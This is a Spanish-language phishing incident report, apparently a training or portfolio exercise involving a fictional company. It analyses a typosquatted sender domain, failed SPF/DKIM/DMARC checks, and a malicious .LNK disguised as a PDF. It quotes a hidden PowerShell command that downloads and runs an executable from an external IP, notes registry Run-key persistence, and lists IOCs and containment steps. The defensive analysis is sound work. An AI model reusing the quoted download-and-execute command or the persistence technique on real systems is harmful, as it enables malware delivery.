## Resumen

Una usuario del departamento de Contabilidad reportó un correo electrónico que le pareció sospechoso antes de interactuar con él. El objetivo de la investigación fue determinar si se trataba de un correo legítimo o de una campaña de phishing y evaluar el posible impacto dentro de la organización.

## Información inicial

**Empresa:** Contoso Manufacturing

**Fecha:** 16 de junio de 2026

**Usuario:** María González

**Departamento:** Contabilidad

**Tipo de incidente:** Correo sospechoso

**Estado inicial:** El usuario no abrió el archivo adjunto ni hizo clic en enlaces.

## Investigación

El remitente del correo fue:

facturacion@proveed0r-pagos.com

Durante la revisión se observó que el dominio utilizaba un **lookalike domain (typosquatting)**, reemplazando la letra **"o"** por el número **"0"**, con el objetivo de hacerse pasar por un proveedor legítimo.

Posteriormente se analizaron los encabezados del correo electrónico.

Resultados obtenidos:

- SPF: **Fail**
- DKIM: **None**
- DMARC: **Fail**

Estos resultados indicaban que el correo no logró autenticarse correctamente mediante los mecanismos estándar de seguridad utilizados para validar la identidad del remitente.

También se consultó el dominio, encontrando que había sido registrado únicamente cinco días antes del incidente.

## Evidencias

Mediante Splunk se identificó que el mismo correo había sido enviado a **23 usuarios** pertenecientes a los departamentos de Contabilidad, Compras y Finanzas.

Hasta ese momento:

- 21 usuarios no habían abierto el correo.
- 2 usuarios habían abierto el mensaje, pero ninguno ejecutó el archivo adjunto.

Posteriormente el archivo fue analizado en un sandbox (Hybrid Analysis).

El análisis mostró que el supuesto archivo PDF era en realidad un archivo **.LNK (Windows Shortcut)**.

La cadena de ejecución observada fue:

explorer.exe
        ↓
powershell.exe
        ↓
cmd.exe
        ↓
reg.exe

PowerShell ejecutó el siguiente comando:

powershell
powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -Command "Invoke-WebRequest http://185.201.44.98/invoice.exe -OutFile C:\Users\Public\invoice.exe"


Posteriormente se ejecutó:

cmd
invoice.exe


y finalmente se creó persistencia mediante la clave:


HKCU\Software\Microsoft\Windows\CurrentVersion\Run

## Hallazgos

El sandbox clasificó el comportamiento utilizando MITRE ATT&CK:

- T1204 - User Execution
- T1059 - PowerShell
- T1105 - Ingress Tool Transfer
- T1547 - Registry Run Keys

La investigación permitió concluir que el archivo descargaba un ejecutable desde una dirección IP externa y establecía persistencia en el sistema mediante el registro de Windows.



## Indicadores de Compromiso (IOCs)

**Dominio**


proveed0r-pagos.com


**IP**


185.201.44.98


**URL**


http://185.201.44.98/invoice.exe


**Archivo descargado**


invoice.exe


**Ruta**

C:\Users\Public\invoice.exe

**Clave del Registro**

HKCU\Software\Microsoft\Windows\CurrentVersion\Run


## Acciones recomendadas

- Bloquear el dominio malicioso.
- Bloquear la dirección IP identificada.
- Notificar a todos los usuarios que recibieron el correo.
- Buscar en el SIEM otros equipos que hayan recibido o ejecutado el archivo.
- Monitorear intentos de conexión hacia la IP identificada.
- Agregar los IOCs a las herramientas de seguridad de la organización.


## Conclusión

La evidencia obtenida permitió clasificar el incidente como una campaña de phishing. El atacante utilizó un dominio lookalike para aparentar ser un proveedor legítimo y distribuyó masivamente un correo con un archivo .LNK disfrazado de documento PDF. Al ejecutarse, el archivo lanzaba PowerShell con `ExecutionPolicy Bypass`, descargaba un ejecutable desde una dirección IP maliciosa y establecía persistencia mediante la clave `Run` del registro de Windows.

Gracias a que la usuaria reportó el correo antes de abrir el archivo y al análisis realizado, fue posible identificar el ataque y recomendar medidas de contención antes de que comprometiera otros equipos.

## Lecciones aprendidas

- No todos los archivos con apariencia de PDF son realmente documentos; un archivo `.lnk` puede ejecutar comandos.
- Los mecanismos SPF, DKIM y DMARC ayudan a verificar la autenticidad de un correo electrónico.
- Un dominio registrado recientemente y con técnicas de **lookalike** es un fuerte indicador de phishing.
- Antes de analizar un archivo potencialmente malicioso, es recomendable revisar el contexto del correo y sus encabezados.
- Los sandbox permiten observar el comportamiento de un archivo sin poner en riesgo un equipo de producción.
- Los IOCs (IPs, dominios, URLs, hashes, rutas y claves de registro) permiten identificar y contener ataques similares en otros equipos.
- Las decisiones de un analista deben basarse en evidencia técnica y no únicamente en intuición.
